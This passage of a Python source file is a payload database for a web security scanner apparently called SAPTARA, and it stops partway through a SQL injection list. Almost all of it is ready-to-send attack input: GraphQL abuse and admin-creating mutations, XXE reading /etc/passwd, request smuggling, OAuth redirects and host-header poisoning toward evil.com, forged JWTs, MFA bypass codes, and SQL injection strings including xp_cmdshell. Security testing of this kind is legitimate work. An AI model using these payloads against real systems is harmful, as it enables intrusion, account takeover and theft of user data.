"""
Production payload database for SAPTARA security testing.
Covers: SQLi, XSS, Path Traversal, Auth Bypass, Bot Detection,
        API Enumeration, API Security — with encoding variants and WAF bypass techniques.
"""

from typing import List, Tuple


class PayloadDatabase:

    #--- API Security Testing ---

    def get_graphql_introspection_queries(self) -> List[tuple]:
        """(query_payload, description)"""
        return [
            # Full schema introspection
            ('{"query":"{__schema{queryType{name}mutationType{name}subscriptionType{name}types{name kind description fields(includeDeprecated:true){name description args{name description type{name kind ofType{name kind}}}type{name kind ofType{name kind ofType{name kind}}}isDeprecated deprecationReason}inputFields{name description type{name kind ofType{name kind}}}interfaces{name kind ofType{name kind}}enumValues(includeDeprecated:true){name description isDeprecated deprecationReason}possibleTypes{name kind}}directives{name description locations args{name description type{name kind ofType{name kind}}}}}}"}',
             "Full schema introspection"),
            # Simplified introspection
            ('{"query":"{__schema{types{name fields{name type{name}}}}}"}',
             "Simplified type introspection"),
            # Query type only
            ('{"query":"{__type(name:\\"Query\\"){name fields{name type{name kind}}}}"}',
             "Query type fields"),
            # Mutation type
            ('{"query":"{__type(name:\\"Mutation\\"){name fields{name args{name type{name kind}}}}}"}',
             "Mutation type fields"),
            # User type sniffing
            ('{"query":"{__type(name:\\"User\\"){name fields{name type{name}}}}"}',
             "User type field sniffing"),
            # Subscription type
            ('{"query":"{__type(name:\\"Subscription\\"){name fields{name type{name kind}}}}"}',
             "Subscription type fields"),
        ]

    def get_graphql_attack_queries(self) -> List[tuple]:
        """(query_payload, description, severity_indicator)"""
        return [
            # Batch queries (DoS / data harvesting)
            ('[{"query":"{user(id:1){email}}"}, {"query":"{user(id:2){email}}"}, {"query":"{user(id:3){email}}"}, {"query":"{user(id:4){email}}"}, {"query":"{user(id:5){email}}"}]',
             "Batch query — 5 user lookups", "batch"),
            ('[' + ','.join(['{"query":"{__typename}"}'] * 50) + ']',
             "Batch query — 50 requests (DoS)", "batch_dos"),
            # Deeply nested queries (resource exhaustion)
            ('{"query":"{user(id:1){posts{comments{author{posts{comments{author{email}}}}}}}}"}',
             "Deeply nested query (6 levels)", "depth"),
            ('{"query":"{user(id:1){friends{friends{friends{friends{friends{name}}}}}}}"}',
             "Deeply nested query — friends (5 levels)", "depth"),
            # Alias-based attacks (WAF bypass + data extraction)
            ('{"query":"{a:user(id:1){email} b:user(id:2){email} c:user(id:3){email} d:user(id:4){email} e:user(id:5){email}}"}',
             "Alias-based user enumeration (5 aliases)", "alias"),
            ('{"query":"{' + ' '.join([f'u{i}:user(id:{i}){{email password}}' for i in range(1, 21)]) + '}"}',
             "Alias-based mass enumeration (20 aliases)", "alias_mass"),
            # Fragment abuse
            ('{"query":"fragment F on User{email password} {user(id:1){...F}}"}',
             "Fragment-based sensitive field extraction", "fragment"),
            # Directive abuse
            ('{"query":"{user(id:1){email @include(if:true) password @include(if:true)}}"}',
             "Directive abuse — include sensitive fields", "directive"),
            # SQL injection through GraphQL variables
            ('{"query":"query($id:ID!){user(id:$id){email}}","variables":{"id":"1 OR 1=1"}}',
             "SQLi through GraphQL variables", "sqli"),
            ('{"query":"query($name:String!){user(name:$name){id email}}","variables":{"name":"admin\\\' OR \\\'1\\\'=\\\'1"}}',
             "SQLi in string variable", "sqli"),
            # Field suggestion abuse (information leak)
            ('{"query":"{user(id:1){doesNotExist}}"}',
             "Field suggestion probe — error message info leak", "suggestion"),
            # Mutation abuse
            ('{"query":"mutation{createUser(input:{username:\\"hacker\\",role:\\"admin\\",email:\\"h@h.com\\",password:\\"Hack!2024\\"}){id role}}"}',
             "Mutation — create admin user", "mutation"),
            ('{"query":"mutation{updateUser(id:1,input:{role:\\"admin\\"}){id role}}"}',
             "Mutation — escalate to admin", "mutation"),
            ('{"query":"mutation{deleteUser(id:1){id}}"}',
             "Mutation — delete user", "mutation"),
        ]

    def get_graphql_endpoints(self) -> List[str]:
        """Common GraphQL endpoint paths"""
        return [
            "/graphql",
            "/api/graphql",
            "/graphql/",
            "/api/graphql/",
            "/v1/graphql",
            "/v2/graphql",
            "/query",
            "/api/query",
            "/gql",
            "/api/gql",
        ]

    def get_rest_api_attack_payloads(self) -> List[tuple]:
        """(description, method, endpoint, headers, body, expected_vuln_indicator)"""
        return [
            # Content-Type confusion attacks
            ("JSON → XML content-type confusion",
             "POST", "/api/users/", {"Content-Type": "application/xml"},
             '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><user><name>&xxe;</name></user>',
             "xxe"),
            ("JSON body with XML content-type",
             "POST", "/api/auth/login/", {"Content-Type": "application/xml"},
             '<login><username>admin</username><password>password</password></login>',
             "content_type"),
            ("Form body to JSON endpoint",
             "POST", "/api/users/", {"Content-Type": "application/x-www-form-urlencoded"},
             "username=admin&role=admin&is_admin=true",
             "content_type"),
            ("Multipart to JSON endpoint",
             "POST", "/api/users/profile/",
             {"Content-Type": "multipart/form-data; boundary=----BOUNDARY"},
             "------BOUNDARY\r\nContent-Disposition: form-data; name=\"role\"\r\n\r\nadmin\r\n------BOUNDARY--",
             "content_type"),

            # HTTP Request Smuggling (CL/TE desync indicators)
            ("CL.TE smuggling probe",
             "POST", "/", {"Content-Length": "6", "Transfer-Encoding": "chunked"},
             "0\r\n\r\nG",
             "smuggling"),
            ("TE.CL smuggling probe",
             "POST", "/", {"Transfer-Encoding": "chunked", "Content-Length": "3"},
             "1\r\nG\r\n0\r\n\r\n",
             "smuggling"),
            ("TE.TE obfuscation",
             "POST", "/", {"Transfer-Encoding": "chunked", "Transfer-encoding": "x"},
             "0\r\n\r\n",
             "smuggling"),
            ("Transfer-Encoding variations",
             "POST", "/", {"Transfer-Encoding": " chunked"},
             "0\r\n\r\n",
             "smuggling"),

            # JSON injection / pollution
            ("Duplicate key injection",
             "POST", "/api/auth/login/",
             {"Content-Type": "application/json"},
             '{"username":"user","password":"pass","username":"admin"}',
             "json_pollution"),
            ("JSON prototype pollution",
             "POST", "/api/users/profile/",
             {"Content-Type": "application/json"},
             '{"__proto__":{"isAdmin":true},"constructor":{"prototype":{"isAdmin":true}}}',
             "prototype_pollution"),
            ("Nested JSON overflow",
             "POST", "/api/users/",
             {"Content-Type": "application/json"},
             '{"user":{"user":{"user":{"user":{"user":{"role":"admin"}}}}}}',
             "json_nesting"),

            # API versioning bypass
            ("API version bypass v1→v0",
             "GET", "/api/v0/users/", {}, None, "version_bypass"),
            ("API version bypass v1→v99",
             "GET", "/api/v99/admin/", {}, None, "version_bypass"),
            ("API version via header",
             "GET", "/api/users/", {"API-Version": "0.1", "X-API-Version": "0.1"}, None,
             "version_bypass"),
            ("API version via accept header",
             "GET", "/api/users/",
             {"Accept": "application/vnd.api+json;version=0.1"}, None,
             "version_bypass"),

            # HTTP method override in REST
            ("PATCH via POST with override",
             "POST", "/api/users/1/",
             {"X-HTTP-Method-Override": "PATCH", "Content-Type": "application/json"},
             '{"role":"admin"}',
             "method_override"),
            ("DELETE via GET with override",
             "GET", "/api/users/1/",
             {"X-HTTP-Method-Override": "DELETE"}, None,
             "method_override"),
        ]

    def get_request_smuggling_probes(self) -> List[tuple]:
        """(description, raw_request_modification, detection_method)"""
        return [
            ("CL.TE basic", "cl_te", "timeout"),
            ("TE.CL basic", "te_cl", "status_diff"),
            ("TE.TE obfuscation — newline", "te_te_newline", "status_diff"),
            ("TE.TE obfuscation — space", "te_te_space", "status_diff"),
            ("TE.TE obfuscation — case", "te_te_case", "status_diff"),
            ("H2.CL smuggling", "h2_cl", "timeout"),
        ]

    def get_api_abuse_endpoints(self) -> List[tuple]:
        """(endpoint, methods_to_test, description)"""
        return [
            ("/api/", ["GET", "POST", "PUT", "DELETE", "PATCH", "OPTIONS"], "API root"),
            ("/api/v1/", ["GET", "OPTIONS"], "API v1 root"),
            ("/api/v2/", ["GET", "OPTIONS"], "API v2 root"),
            ("/api/users/", ["GET", "POST", "OPTIONS"], "Users endpoint"),
            ("/api/admin/", ["GET", "POST", "OPTIONS"], "Admin endpoint"),
            ("/api/internal/", ["GET", "OPTIONS"], "Internal endpoint"),
            ("/api/health/", ["GET"], "Health endpoint"),
            ("/api/debug/", ["GET"], "Debug endpoint"),
            ("/api/config/", ["GET"], "Config endpoint"),
            ("/api/batch/", ["POST"], "Batch endpoint"),
            ("/api/bulk/", ["POST"], "Bulk endpoint"),
            ("/api/export/", ["GET", "POST"], "Export endpoint"),
            ("/api/import/", ["POST"], "Import endpoint"),
            ("/api/webhook/", ["POST"], "Webhook endpoint"),
            ("/api/callback/", ["POST", "GET"], "Callback endpoint"),
        ]

    #--- Authentication Flow Testing ---

    def get_oauth_bypass_payloads(self) -> List[tuple]:
        """(description, endpoint, method, headers, body, vuln_type)"""
        return [
            # redirect_uri manipulation
            ("OAuth redirect_uri — external domain",
             "/api/auth/authorize/", "GET", {},
             {"client_id": "test", "redirect_uri": "https://evil.com/callback", "response_type": "code"},
             "redirect_uri"),
            ("OAuth redirect_uri — subdomain takeover",
             "/api/auth/authorize/", "GET", {},
             {"client_id": "test", "redirect_uri": "https://evil.legitimate.com/callback", "response_type": "code"},
             "redirect_uri"),
            ("OAuth redirect_uri — open redirect chain",
             "/api/auth/authorize/", "GET", {},
             {"client_id": "test", "redirect_uri": "https://legitimate.com/redirect?url=https://evil.com", "response_type": "code"},
             "redirect_uri"),
            ("OAuth redirect_uri — path traversal",
             "/api/auth/authorize/", "GET", {},
             {"client_id": "test", "redirect_uri": "https://legitimate.com/../evil", "response_type": "code"},
             "redirect_uri"),
            ("OAuth redirect_uri — localhost",
             "/api/auth/authorize/", "GET", {},
             {"client_id": "test", "redirect_uri": "http://localhost/callback", "response_type": "code"},
             "redirect_uri"),
            ("OAuth redirect_uri — javascript scheme",
             "/api/auth/authorize/", "GET", {},
             {"client_id": "test", "redirect_uri": "javascript:alert(1)", "response_type": "code"},
             "redirect_uri"),
            # Missing state parameter (CSRF on OAuth)
            ("OAuth missing state parameter",
             "/api/auth/authorize/", "GET", {},
             {"client_id": "test", "redirect_uri": "https://legitimate.com/callback", "response_type": "code"},
             "missing_state"),
            # Token exchange abuse
            ("OAuth token exchange — reuse auth code",
             "/api/auth/token/", "POST", {"Content-Type": "application/x-www-form-urlencoded"},
             "grant_type=authorization_code&code=REUSED_CODE_12345&redirect_uri=https://legitimate.com/callback",
             "code_reuse"),
            ("OAuth token exchange — expired code",
             "/api/auth/token/", "POST", {"Content-Type": "application/x-www-form-urlencoded"},
             "grant_type=authorization_code&code=EXPIRED_CODE_OLD&redirect_uri=https://legitimate.com/callback",
             "code_reuse"),
            # Client credential stuffing
            ("OAuth client_credentials with default secrets",
             "/api/auth/token/", "POST", {"Content-Type": "application/x-www-form-urlencoded"},
             "grant_type=client_credentials&client_id=admin&client_secret=admin",
             "client_creds"),
            ("OAuth client_credentials with common secrets",
             "/api/auth/token/", "POST", {"Content-Type": "application/x-www-form-urlencoded"},
             "grant_type=client_credentials&client_id=app&client_secret=secret",
             "client_creds"),
            # Scope escalation
            ("OAuth scope escalation — request admin",
             "/api/auth/authorize/", "GET", {},
             {"client_id": "test", "redirect_uri": "https://legitimate.com/callback",
              "response_type": "code", "scope": "admin read write delete"},
             "scope_escalation"),
            ("OAuth scope escalation — wildcard",
             "/api/auth/authorize/", "GET", {},
             {"client_id": "test", "redirect_uri": "https://legitimate.com/callback",
              "response_type": "code", "scope": "*"},
             "scope_escalation"),
        ]

    def get_password_reset_payloads(self) -> List[tuple]:
        """(description, endpoint, method, headers, body, vuln_type)"""
        return [
            # Token predictability / reuse
            ("Password reset — valid email",
             "/api/auth/password-reset/", "POST",
             {"Content-Type": "application/json"},
             '{"email":"admin@example.com"}',
             "reset_request"),
            ("Password reset — user enumeration via timing",
             "/api/auth/password-reset/", "POST",
             {"Content-Type": "application/json"},
             '{"email":"nonexistent_user_12345@nowhere.invalid"}',
             "user_enum"),
            # Token manipulation
            ("Password reset — short token",
             "/api/auth/password-reset/confirm/", "POST",
             {"Content-Type": "application/json"},
             '{"token":"1234","new_password":"NewPass!2024"}',
             "weak_token"),
            ("Password reset — numeric token brute",
             "/api/auth/password-reset/confirm/", "POST",
             {"Content-Type": "application/json"},
             '{"token":"000000","new_password":"NewPass!2024"}',
             "weak_token"),
            ("Password reset — token reuse",
             "/api/auth/password-reset/confirm/", "POST",
             {"Content-Type": "application/json"},
             '{"token":"ALREADY_USED_TOKEN","new_password":"NewPass!2024"}',
             "token_reuse"),
            # Host header poisoning for reset link
            ("Password reset — host header poisoning",
             "/api/auth/password-reset/", "POST",
             {"Content-Type": "application/json", "Host": "evil.com",
              "X-Forwarded-Host": "evil.com"},
             '{"email":"admin@example.com"}',
             "host_poison"),
            # Account takeover via email parameter injection
            ("Password reset — email param injection (CC)",
             "/api/auth/password-reset/", "POST",
             {"Content-Type": "application/json"},
             '{"email":"victim@example.com\\ncc:attacker@evil.com"}',
             "email_inject"),
            ("Password reset — email array injection",
             "/api/auth/password-reset/", "POST",
             {"Content-Type": "application/json"},
             '{"email":["victim@example.com","attacker@evil.com"]}',
             "email_inject"),
            # IDOR on reset
            ("Password reset — IDOR via user_id",
             "/api/auth/password-reset/", "POST",
             {"Content-Type": "application/json"},
             '{"user_id":1,"new_password":"Hacked!2024"}',
             "idor_reset"),
            ("Password reset — IDOR via username",
             "/api/auth/password-reset/", "POST",
             {"Content-Type": "application/json"},
             '{"username":"admin","new_password":"Hacked!2024"}',
             "idor_reset"),
        ]

    def get_mfa_bypass_payloads(self) -> List[tuple]:
        """(description, endpoint, method, headers, body, vuln_type)"""
        return [
            # Direct access without MFA
            ("MFA bypass — skip verification step",
             "/api/users/profile/", "GET",
             {"Authorization": "Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VyX2lkIjoxLCJtZmFfdmVyaWZpZWQiOmZhbHNlLCJleHAiOjk5OTk5OTk5OTl9.placeholder"},
             None, "skip_mfa"),
            # MFA code brute force
            ("MFA bypass — code 000000",
             "/api/auth/mfa/verify/", "POST",
             {"Content-Type": "application/json"},
             '{"code":"000000"}',
             "brute_mfa"),
            ("MFA bypass — code 123456",
             "/api/auth/mfa/verify/", "POST",
             {"Content-Type": "application/json"},
             '{"code":"123456"}',
             "brute_mfa"),
            ("MFA bypass — code 111111",
             "/api/auth/mfa/verify/", "POST",
             {"Content-Type": "application/json"},
             '{"code":"111111"}',
             "brute_mfa"),
            ("MFA bypass — null code",
             "/api/auth/mfa/verify/", "POST",
             {"Content-Type": "application/json"},
             '{"code":null}',
             "brute_mfa"),
            ("MFA bypass — empty code",
             "/api/auth/mfa/verify/", "POST",
             {"Content-Type": "application/json"},
             '{"code":""}',
             "brute_mfa"),
            # MFA status manipulation
            ("MFA bypass — disable via profile update",
             "/api/users/profile/", "PUT",
             {"Content-Type": "application/json"},
             '{"mfa_enabled":false,"two_factor":false}',
             "disable_mfa"),
            ("MFA bypass — set verified flag",
             "/api/users/profile/", "PUT",
             {"Content-Type": "application/json"},
             '{"mfa_verified":true,"otp_verified":true}',
             "disable_mfa"),
            # Backup code abuse
            ("MFA bypass — common backup code",
             "/api/auth/mfa/verify/", "POST",
             {"Content-Type": "application/json"},
             '{"backup_code":"12345678"}',
             "backup_code"),
            ("MFA bypass — all-zeros backup",
             "/api/auth/mfa/verify/", "POST",
             {"Content-Type": "application/json"},
             '{"backup_code":"00000000"}',
             "backup_code"),
        ]

    def get_session_abuse_payloads(self) -> List[tuple]:
        """(description, endpoint, method, headers, body, vuln_type)"""
        return [
            # Concurrent session testing
            ("Session — concurrent login no invalidation",
             "/api/auth/login/", "POST",
             {"Content-Type": "application/json"},
             '{"username":"probe","password":"probe"}',
             "concurrent"),
            # Session fixation
            ("Session — fixation via cookie",
             "/api/auth/login/", "POST",
             {"Content-Type": "application/json",
              "Cookie": "sessionid=ATTACKER_FIXED_SESSION_XYZ"},
             '{"username":"probe","password":"probe"}',
             "fixation"),
            ("Session — fixation via URL parameter",
             "/api/auth/login/?sessionid=ATTACKER_FIXED_SESSION", "POST",
             {"Content-Type": "application/json"},
             '{"username":"probe","password":"probe"}',
             "fixation"),
            # JWT manipulation
            ("JWT — algorithm none",
             "/api/users/profile/", "GET",
             {"Authorization": "Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJub25lIn0.eyJ1c2VyX2lkIjoxLCJyb2xlIjoiYWRtaW4iLCJleHAiOjk5OTk5OTk5OTl9."},
             None, "jwt_none"),
            ("JWT — empty signature",
             "/api/users/profile/", "GET",
             {"Authorization": "Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VyX2lkIjoxLCJyb2xlIjoiYWRtaW4iLCJleHAiOjk5OTk5OTk5OTl9."},
             None, "jwt_empty_sig"),
            ("JWT — expired token acceptance",
             "/api/users/profile/", "GET",
             {"Authorization": "Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VyX2lkIjoxLCJyb2xlIjoiYWRtaW4iLCJleHAiOjF9.invalid"},
             None, "jwt_expired"),
            ("JWT — kid injection",
             "/api/users/profile/", "GET",
             {"Authorization": "Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiIsImtpZCI6Ii4uLy4uLy4uL2V0Yy9wYXNzd2QifQ.eyJ1c2VyX2lkIjoxfQ.invalid"},
             None, "jwt_kid"),
            ("JWT — jwk header injection",
             "/api/users/profile/", "GET",
             {"Authorization": "Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIsImp3ayI6eyJrdHkiOiJSU0EiLCJuIjoiMCIsImUiOiIwIn19.eyJ1c2VyX2lkIjoxLCJyb2xlIjoiYWRtaW4ifQ.invalid"},
             None, "jwt_jwk"),
            # Logout invalidation
            ("Session — access after logout",
             "/api/users/profile/", "GET",
             {"Authorization": "Bearer PREVIOUSLY_VALID_TOKEN_AFTER_LOGOUT"},
             None, "logout_invalidation"),
        ]

    def get_auth_endpoints(self) -> List[tuple]:
        """(endpoint, description)"""
        return [
            ("/api/auth/login/", "Login"),
            ("/api/auth/register/", "Registration"),
            ("/api/auth/logout/", "Logout"),
            ("/api/auth/token/", "Token endpoint"),
            ("/api/auth/token/refresh/", "Token refresh"),
            ("/api/auth/password-reset/", "Password reset request"),
            ("/api/auth/password-reset/confirm/", "Password reset confirm"),
            ("/api/auth/password/change/", "Password change"),
            ("/api/auth/mfa/setup/", "MFA setup"),
            ("/api/auth/mfa/verify/", "MFA verify"),
            ("/api/auth/mfa/disable/", "MFA disable"),
            ("/api/auth/authorize/", "OAuth authorize"),
            ("/api/auth/callback/", "OAuth callback"),
            ("/api/auth/sso/", "SSO endpoint"),
            ("/api/auth/saml/", "SAML endpoint"),
            ("/login", "Login page"),
            ("/signin", "Sign in page"),
            ("/signup", "Sign up page"),
            ("/register", "Register page"),
            ("/oauth/authorize", "OAuth authorize alt"),
            ("/oauth/token", "OAuth token alt"),
            ("/.well-known/openid-configuration", "OIDC discovery"),
        ]

    #--- A03:2025 Software Supply Chain Failures (NEW) ---

    def get_supply_chain_endpoints(self) -> List[tuple]:
        """(endpoint, description, indicator_patterns)"""
        return [
            # Package manifests — exposed dependency info
            ("/package.json", "npm package manifest", ["dependencies", "devdependencies", "scripts"]),
            ("/package-lock.json", "npm lockfile", ["resolved", "integrity", "node_modules"]),
            ("/yarn.lock", "Yarn lockfile", ["resolved", "integrity", "dependencies"]),
            ("/pnpm-lock.yaml", "pnpm lockfile", ["specifiers", "dependencies"]),
            ("/composer.json", "PHP Composer manifest", ["require", "autoload"]),
            ("/composer.lock", "PHP Composer lockfile", ["packages", "content-hash"]),
            ("/Gemfile", "Ruby Gemfile", ["gem ", "source"]),
            ("/Gemfile.lock", "Ruby lockfile", ["specs:", "bundled with"]),
            ("/requirements.txt", "Python requirements", ["=="]),
            ("/Pipfile", "Python Pipfile", ["packages", "dev-packages"]),
            ("/Pipfile.lock", "Python Pipfile lock", ["default", "sha256"]),
            ("/poetry.lock", "Python Poetry lock", ["package", "content-hash"]),
            ("/go.sum", "Go checksum", ["h1:", "go.sum"]),
            ("/go.mod", "Go modules", ["module", "require"]),
            ("/Cargo.lock", "Rust Cargo lock", ["package", "checksum"]),
            ("/pom.xml", "Java Maven POM", ["<dependency>", "groupid", "artifactid"]),
            ("/build.gradle", "Gradle build", ["implementation", "dependencies"]),
            # CI/CD config exposure
            ("/.github/workflows/", "GitHub Actions", ["jobs:", "steps:", "run:"]),
            ("/.gitlab-ci.yml", "GitLab CI config", ["stages:", "script:"]),
            ("/.circleci/config.yml", "CircleCI config", ["jobs:", "steps:"]),
            ("/Jenkinsfile", "Jenkins pipeline", ["pipeline", "agent", "stages"]),
            ("/.travis.yml", "Travis CI config", ["script:", "language:"]),
            # Docker/infrastructure exposure
            ("/Dockerfile", "Dockerfile", ["from", "run", "copy", "cmd"]),
            ("/docker-compose.yml", "Docker Compose", ["services:", "image:", "ports:"]),
            ("/docker-compose.yaml", "Docker Compose (yaml)", ["services:", "image:"]),
            ("/.dockerignore", "Docker ignore", ["node_modules", ".git"]),
            # Terraform / IaC
            ("/terraform.tfstate", "Terraform state (CRITICAL)", ["resources", "outputs", "provider"]),
            ("/main.tf", "Terraform config", ["resource", "provider", "variable"]),
            ("/.terraform/", "Terraform dir", ["modules", "providers"]),
            # NPM/Yarn scripts that may leak build secrets
            ("/npm-debug.log", "npm debug log", ["error", "npm"]),
            ("/yarn-error.log", "Yarn error log", ["error", "yarn"]),
            # SBOM files
            ("/sbom.json", "Software Bill of Materials", ["components", "bomFormat"]),
            ("/bom.xml", "CycloneDX SBOM", ["bom", "component"]),
        ]

    def get_supply_chain_version_patterns(self) -> List[tuple]:
        """(header_or_body_pattern, description, severity)"""
        return [
            # Known vulnerable framework versions in responses
            ("x-powered-by", "X-Powered-By header leaks tech stack", "low"),
            ("server", "Server header leaks version", "low"),
            ("x-aspnet-version", "ASP.NET version exposed", "low"),
            ("x-aspnetmvc-version", "ASP.NET MVC version exposed", "low"),
            # Outdated indicators in body/errors
            ("jquery/1.", "jQuery 1.x (EOL, XSS vulnerabilities)", "medium"),
            ("jquery/2.", "jQuery 2.x (EOL, XSS vulnerabilities)", "medium"),
            ("angular.js/1.", "AngularJS 1.x (EOL, prototype pollution)", "medium"),
            ("bootstrap/3.", "Bootstrap 3.x (EOL, XSS in tooltips)", "low"),
            ("react/16.", "React 16.x (outdated, missing security fixes)", "low"),
            ("lodash/4.17.1", "Lodash <4.17.21 (prototype pollution CVE-2021-23337)", "high"),
            ("moment.js", "Moment.js (deprecated, ReDoS vulnerabilities)", "low"),
            ("log4j", "Log4j reference (check for Log4Shell CVE-2021-44228)", "critical"),
            ("spring-boot/2.", "Spring Boot 2.x (check for Spring4Shell)", "medium"),
            ("struts/2.", "Apache Struts 2.x (multiple critical RCEs)", "high"),
            ("wordpress/5.", "WordPress 5.x (check for known CVEs)", "medium"),
            ("php/7.", "PHP 7.x (EOL since Nov 2022)", "medium"),
            ("php/5.", "PHP 5.x (EOL, critical vulnerabilities)", "high"),
            ("python/2.", "Python 2.x (EOL since Jan 2020)", "high"),
            ("node/12.", "Node.js 12.x (EOL)", "medium"),
            ("node/14.", "Node.js 14.x (EOL since Apr 2023)", "medium"),
            ("openssl/1.0.", "OpenSSL 1.0.x (EOL, Heartbleed-era)", "critical"),
            ("openssl/1.1.0", "OpenSSL 1.1.0 (EOL)", "high"),
        ]

    #--- A10:2025 Mishandling of Exceptional Conditions (NEW) ---

    def get_error_handling_payloads(self) -> List[tuple]:
        """(description, endpoint, method, payload_or_headers, trigger_type)"""
        return [
            # Malformed inputs that trigger exception handling
            ("Integer overflow in ID", "/api/users/99999999999999999999/", "GET", None, "overflow"),
            ("Float in integer field", "/api/users/1.5/", "GET", None, "type_error"),
            ("Negative ID", "/api/users/-1/", "GET", None, "boundary"),
            ("Zero-length body POST", "/api/users/", "POST", "", "empty_body"),
            ("Extremely long URL path", "/api/" + "a" * 5000, "GET", None, "overflow"),
            ("Null bytes in path", "/api/users/%00/", "GET", None, "null_byte"),
            ("Unicode snowman in path", "/api/users/☃/", "GET", None, "unicode"),
            ("Emoji in parameter", "/api/search/?q=🔥💀🐛", "GET", None, "unicode"),
            ("Malformed JSON body", "/api/users/", "POST", "{invalid", "malformed"),
            ("Empty JSON object", "/api/users/", "POST", "{}", "empty"),
            ("Array instead of object", "/api/users/", "POST", "[]", "type_mismatch"),
            ("Deeply nested JSON", "/api/users/", "POST",
             '{"a":' * 100 + '1' + '}' * 100, "depth_bomb"),
            ("Extremely large payload", "/api/users/", "POST",
             '{"data":"' + 'X' * 100000 + '"}', "large_payload"),
            ("Content-Type mismatch", "/api/users/", "POST", "<xml>not json</xml>", "ct_mismatch"),
            ("Binary data as JSON", "/api/users/", "POST", "\x00\x01\x02\x03\x04", "binary"),
            # Headers that trigger errors
            ("Missing Content-Type", "/api/users/", "POST", '{"test":1}', "missing_ct"),
            ("Extremely long header", "/api/", "GET", None, "long_header"),
            ("Invalid Accept header", "/api/users/", "GET", None, "invalid_accept"),
            # Method confusion
            ("CONNECT method", "/api/", "CONNECT", None, "invalid_method"),
            ("PROPFIND method", "/api/", "PROPFIND", None, "invalid_method"),
            # Timeout / resource exhaustion signals
            ("Slow POST (partial body)", "/api/users/", "POST", '{"incomplete', "partial"),
            # SQL/injection in unexpected places
            ("SQL in Accept header", "/api/users/", "GET", None, "header_injection"),
            ("XSS in Referer", "/api/", "GET", None, "header_injection"),
        ]

    def get_error_disclosure_patterns(self) -> List[str]:
        """Patterns that indicate verbose error / stack trace exposure"""
        return [
            # Python
            "traceback (most recent call last)",
            "file \"", "line ", ", in ",
            "syntaxerror:", "nameerror:", "typeerror:",
            "keyerror:", "valueerror:", "attributeerror:",
            "importerror:", "indexerror:", "zerodivisionerror:",
            "django.core.exceptions",
            "flask.debughelpers",
            # Java
            "java.lang.nullpointerexception",
            "java.lang.classnotfoundexception",
            "at sun.reflect",
            "at java.base/",
            "caused by:",
            "org.springframework",
            "javax.servlet",
            # JavaScript/Node
            "referenceerror:", "syntaxerror:",
            "at object.<anonymous>",
            "at module._compile",
            "node_modules/",
            "cannot read property",
            "cannot read properties of undefined",
            "unhandledpromiserejectionwarning",
            # PHP
            "fatal error:", "parse error:",
            "warning:", "notice:",
            "on line ", "in /var/www",
            "stack trace:", "#0 ",
            # Ruby/Rails
            "actioncontroller::routingerror",
            "nomethoderror", "activerecord::",
            "app/controllers/", "app/models/",
            # .NET
            "system.nullreferenceexception",
            "system.invalidoperationexception",
            "unhandled exception",
            "server error in '/' application",
            "stack trace:", "source error:",
            # Generic
            "internal server error",
            "debug", "stacktrace", "backtrace",
            "error in", "exception in",
            "sql syntax", "database error",
            "connection refused", "timeout expired",
        ]

    #--- SQL Injection ---

    def get_sql_injection_payloads(self) -> List[str]:
        return [
            #--- Classic auth bypass ---
            "' OR '1'='1", "' OR 1=1--", "' OR 1=1#", "' OR 1=1/*",
            "') OR ('1'='1", "')) OR (('1'='1",
            "admin'--", "admin'#", "admin'/*",
            "' OR 'x'='x", "\" OR \"x\"=\"x",
            "1' OR '1'='1'--", "1 OR 1=1",
            "' OR 1-- -", "') OR 1-- -",

            #--- Union-based ---
            "' UNION SELECT NULL--",
            "' UNION SELECT NULL,NULL--",
            "' UNION SELECT NULL,NULL,NULL--",
            "' UNION SELECT 1,2,3--",
            "' UNION SELECT 1,2,3,4--",
            "' UNION SELECT 1,2,3,4,5--",
            "' UNION ALL SELECT NULL--",
            "' UNION ALL SELECT 1,2,3--",
            "' UNION SELECT user(),version(),database()--",
            "' UNION SELECT @@version,NULL,NULL--",
            "' UNION SELECT table_name,NULL FROM information_schema.tables--",
            "' UNION SELECT column_name,NULL FROM information_schema.columns--",
            "' UNION SELECT username,password FROM users--",
            "' UNION SELECT load_file('/etc/passwd'),NULL--",
            "1 UNION SELECT NULL,NULL,NULL--",
            "1' UNION SELECT NULL,NULL,NULL--",

            #--- Error-based ---
            "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version()),0x7e))--",
            "' AND UPDATEXML(1,CONCAT(0x7e,(SELECT version()),0x7e),1)--",
            "' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
            "' AND EXP(~(SELECT * FROM (SELECT version())a))--",
            "' OR 1 GROUP BY CONCAT(version(),FLOOR(RAND(0)*2)) HAVING MIN(0)--",
            "' AND GTID_SUBSET(CONCAT(0x7e,(SELECT version()),0x7e),1)--",
            # PostgreSQL error-based
            "' AND 1=CAST((SELECT version()) AS int)--",
            "' AND 1=(SELECT 1 FROM(SELECT COUNT(*),CONCAT((SELECT version()),FLOOR(RAND(0)*2))x FROM pg_catalog.pg_tables GROUP BY x)a)--",
            # MSSQL error-based
            "' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--",
            "'; SELECT 1/0--",

            #--- Time-based blind ---
            "'; WAITFOR DELAY '0:0:5'--",
            "'; WAITFOR DELAY '0:0:5'--; --",
            "'; SELECT SLEEP(5)--",
            "' AND SLEEP(5)--",
            "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
            "' OR SLEEP(5)--",
            "1; WAITFOR DELAY '0:0:5'--",
            "'; SELECT pg_sleep(5)--",
            "' AND 1=(SELECT 1 FROM pg_sleep(5))--",
            "'; EXEC xp_cmdshell('ping -n 5 127.0.0.1')--",
            "' AND BENCHMARK(5000000,MD5('test'))--",
            "' OR BENCHMARK(5000000,SHA1('test'))--",

            #--- Boolean-based blind ---
            "' AND 1=1--", "' AND 1=2--",
            "' AND 'a'='a", "' AND 'a'='b",
            "' AND SUBSTRING(@@version,1,1)='5'--",
            "' AND SUBSTRING(@@version,1,1)='8'--",
